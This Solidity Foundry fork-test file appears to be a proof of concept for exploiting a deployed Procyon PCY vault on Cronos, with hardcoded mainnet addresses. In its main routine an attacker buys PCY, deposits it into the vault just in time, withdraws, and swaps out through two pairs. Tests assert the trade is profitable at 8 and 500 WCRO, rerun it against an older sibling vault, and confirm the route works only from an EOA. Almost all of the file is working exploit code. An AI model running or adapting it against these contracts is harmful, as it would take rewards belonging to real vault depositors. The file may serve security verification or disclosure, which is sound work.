// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function store(address target, bytes32 slot, bytes32 value) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPair is IERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IVault {
    function deposit(uint256 amount) external;
    function withdraw(uint256 shares) external;
    function balanceOf() external view returns (uint256);
    function available() external view returns (uint256);
    function totalShares() external view returns (uint256);
    function userInfo(address) external view returns (uint256, uint256, uint256, uint256);
    function getPricePerFullShare() external view returns (uint256);
    function paused() external view returns (bool);
    function withdrawFee() external view returns (uint256);
    function withdrawFeePeriod() external view returns (uint256);
}

interface IMC {
    function pendingPCY(uint256 pid, address user) external view returns (uint256);
    function userInfo(uint256 pid, address user) external view returns (uint256, uint256);
}

contract ContractDepositor {
    function tryDeposit(address vault) external returns (bool ok, bytes memory ret) {
        (ok, ret) = vault.call(abi.encodeWithSignature("deposit(uint256)", 1));
    }
}

contract FlashSwapBorrower {
    address constant PAIR_WCRO_USDC = 0x9c6b6Ba26E78c73713BDbBEE02fDa1671326b3a4;
    address constant VAULT = 0x63A3F0a1DC1944FfA8C8fA7cc1F9fb212ce69E9D;
    function go(uint256 amount) external {
        IPair(PAIR_WCRO_USDC).swap(amount, 0, address(this), hex"01");
    }
    function procyonCall(address, uint256, uint256, bytes calldata) external {
        // Any attempt to call the EOA-only vault from flash-swap callback reverts.
        IVault(VAULT).deposit(1);
    }
}

contract ProcyonForkVerificationTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant PCY  = 0xAd421C4F5F091f597361080d47B6f44ED44F155a;
    address constant USDC = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant PAIR_A = 0xFa7Eb59bf6c92796d897e6C252BD6a2a862A408b;
    address constant PAIR_B = 0xf0AE7f424d0ef955C38B613df5cadB2A64288E6A;
    address constant VAULT = 0x63A3F0a1DC1944FfA8C8fA7cc1F9fb212ce69E9D;
    address constant MC = 0x27e85F98B48D447D0148AFeCa7b149b0E69c2c2e;
    address constant OLD_MC = 0x54132dD31D0697Ca36A2558c87d4cF35486DFAc6;
    address constant OLD_VAULT = 0x762051d44D68199774a651b5958e385639B76719;
    address constant OLD_PCY = 0xABf88a3E18662064E770Ee3acaf614fA27530f09;
    address constant OLD_PAIR = 0x4E87b24360D93C3f1B26154724a40f6636f4aA7A;
    address constant ATTACKER = address(0xBEEF);

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);

    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 a = amountIn * 997;
        return a * reserveOut / (reserveIn * 1000 + a);
    }

    function _runNewVault(uint256 capital, uint256 splitBps) internal returns (uint256 finalWcro, uint256 finalUsdc, uint256 gasUsed) {
        IVault vault = IVault(VAULT);
        IMC mc = IMC(MC);
        IERC20 pcy = IERC20(PCY);
        IERC20 wcro = IERC20(WCRO);
        IERC20 usdc = IERC20(USDC);
        IPair pairA = IPair(PAIR_A);
        IPair pairB = IPair(PAIR_B);

        emit log_named_uint("pendingPCY_before", mc.pendingPCY(0, VAULT));
        emit log_named_uint("vault_totalShares_before", vault.totalShares());
        emit log_named_uint("vault_balanceOf_before", vault.balanceOf());
        emit log_named_uint("pps_before", vault.getPricePerFullShare());

        vm.store(WCRO, keccak256(abi.encode(ATTACKER, uint256(3))), bytes32(capital));
        uint256 g0 = gasleft();
        vm.startPrank(ATTACKER, ATTACKER);

        (uint112 rA0, uint112 rA1, ) = pairA.getReserves();
        uint256 pcyBought = getAmountOut(capital, uint256(rA0), uint256(rA1));
        wcro.transfer(PAIR_A, capital);
        pairA.swap(0, pcyBought, ATTACKER, "");
        emit log_named_uint("pcy_bought", pcyBought);

        pcy.approve(VAULT, type(uint256).max);
        vault.deposit(pcyBought);
        (uint256 aShares, , , ) = vault.userInfo(ATTACKER);
        emit log_named_uint("attacker_shares", aShares);
        emit log_named_uint("vault_balanceOf_after_deposit", vault.balanceOf());
        emit log_named_uint("pps_after_deposit", vault.getPricePerFullShare());

        vault.withdraw(aShares);
        uint256 pcyReceived = pcy.balanceOf(ATTACKER);
        emit log_named_uint("pcy_received_from_vault", pcyReceived);

        uint256 pcyToA = pcyReceived * splitBps / 10000;
        uint256 pcyToB = pcyReceived - pcyToA;
        (uint112 rA0b, uint112 rA1b, ) = pairA.getReserves();
        uint256 wcroOut = getAmountOut(pcyToA, uint256(rA1b), uint256(rA0b));
        pcy.transfer(PAIR_A, pcyToA);
        pairA.swap(wcroOut, 0, ATTACKER, "");

        (uint112 rB0, uint112 rB1, ) = pairB.getReserves();
        uint256 usdcOut = getAmountOut(pcyToB, uint256(rB0), uint256(rB1));
        pcy.transfer(PAIR_B, pcyToB);
        pairB.swap(0, usdcOut, ATTACKER, "");

        vm.stopPrank();
        gasUsed = g0 - gasleft();
        finalWcro = wcro.balanceOf(ATTACKER);
        finalUsdc = usdc.balanceOf(ATTACKER);
        emit log_named_uint("capital_wei", capital);
        emit log_named_uint("split_bps_to_WCRO_pair", splitBps);
        emit log_named_uint("final_wcro", finalWcro);
        emit log_named_uint("final_usdc", finalUsdc);
        emit log_named_uint("gas_used", gasUsed);
        emit log_named_uint("pendingPCY_after", mc.pendingPCY(0, VAULT));
    }

    function test_FreshJit8WCRO() public {
        (uint256 fw, uint256 fu, uint256 gasUsed) = _runNewVault(8 ether, 2800);
        // USD at fresh on-chain WCRO/USDC 0.0325262377223 and USDC $0.99979
        uint256 capUsdE6 = (8 ether * 32526 / 1e18) * 1e6 / 1e6; // 0.2602099 USD -> e6 approx
        uint256 finalUsdE6 = fw * 32526 / 1e18 + fu;
        require(finalUsdE6 > capUsdE6, "not profitable before gas");
        emit log_named_uint("gross_usd_e6", finalUsdE6 - capUsdE6);
        emit log_named_uint("gas_used_for_cost", gasUsed);
    }

    function test_Optimized500WCRO() public {
        (uint256 fw, uint256 fu, uint256 gasUsed) = _runNewVault(500 ether, 3100);
        uint256 capUsdE6 = (500 ether * 32526 / 1e18);
        uint256 finalUsdE6 = fw * 32526 / 1e18 + fu;
        require(finalUsdE6 > capUsdE6, "not profitable before gas");
        emit log_named_uint("gross_usd_e6", finalUsdE6 - capUsdE6);
        emit log_named_uint("gas_used_for_cost", gasUsed);
    }

    function test_Control_ContractCallerBlocked() public {
        ContractDepositor cd = new ContractDepositor();
        (bool ok, bytes memory ret) = cd.tryDeposit(VAULT);
        emit log_named_string("contract_deposit_success", ok ? "YES" : "NO");
        emit log_named_string("revert_reason", _reason(ret));
        require(!ok, "contract caller must be blocked");
    }

    function _reason(bytes memory ret) internal pure returns (string memory) {
        if (ret.length < 68) return "empty";
        bytes memory s = new bytes(ret.length - 68);
        for (uint256 i = 0; i < s.length; i++) s[i] = ret[i + 68];
        return string(s);
    }

    function test_Sibling_OldVault03() public {
        IVault vault = IVault(OLD_VAULT);
        IMC mc = IMC(OLD_MC);
        IERC20 opcy = IERC20(OLD_PCY);
        IERC20 wcro = IERC20(WCRO);
        IPair pair = IPair(OLD_PAIR);
        uint256 capital = 0.01 ether;
        emit log_named_uint("old_pending_before", mc.pendingPCY(0, OLD_VAULT));
        emit log_named_uint("old_vault_balance_before", vault.balanceOf());
        emit log_named_uint("old_vault_shares_before", vault.totalShares());
        vm.store(WCRO, keccak256(abi.encode(ATTACKER, uint256(3))), bytes32(capital));
        vm.startPrank(ATTACKER, ATTACKER);
        (uint112 r0, uint112 r1, ) = pair.getReserves();
        uint256 bought = getAmountOut(capital, uint256(r0), uint256(r1));
        wcro.transfer(OLD_PAIR, capital);
        pair.swap(0, bought, ATTACKER, "");
        opcy.approve(OLD_VAULT, type(uint256).max);
        vault.deposit(bought);
        (uint256 shares, , , ) = vault.userInfo(ATTACKER);
        vault.withdraw(shares);
        uint256 opcyRecv = opcy.balanceOf(ATTACKER);
        (uint112 r0b, uint112 r1b, ) = pair.getReserves();
        uint256 out = getAmountOut(opcyRecv, uint256(r1b), uint256(r0b));
        opcy.transfer(OLD_PAIR, opcyRecv);
        pair.swap(out, 0, ATTACKER, "");
        vm.stopPrank();
        uint256 finalW = wcro.balanceOf(ATTACKER);
        emit log_named_uint("old_capital", capital);
        emit log_named_uint("old_oldpcy_bought", bought);
        emit log_named_uint("old_shares", shares);
        emit log_named_uint("old_oldpcy_received", opcyRecv);
        emit log_named_uint("old_final_wcro", finalW);
    }

    function test_Control_FlashSwapBorrowerBlocked() public {
        FlashSwapBorrower fb = new FlashSwapBorrower();
        (bool ok, bytes memory ret) = address(fb).call(abi.encodeWithSignature("go(uint256)", 8 ether));
        emit log_named_string("flashswap_borrower_deposit_success", ok ? "YES" : "NO");
        if (!ok) emit log_named_string("flashswap_revert", _reason(ret));
        require(!ok, "flashswap borrower must be blocked by notContract");
    }
}
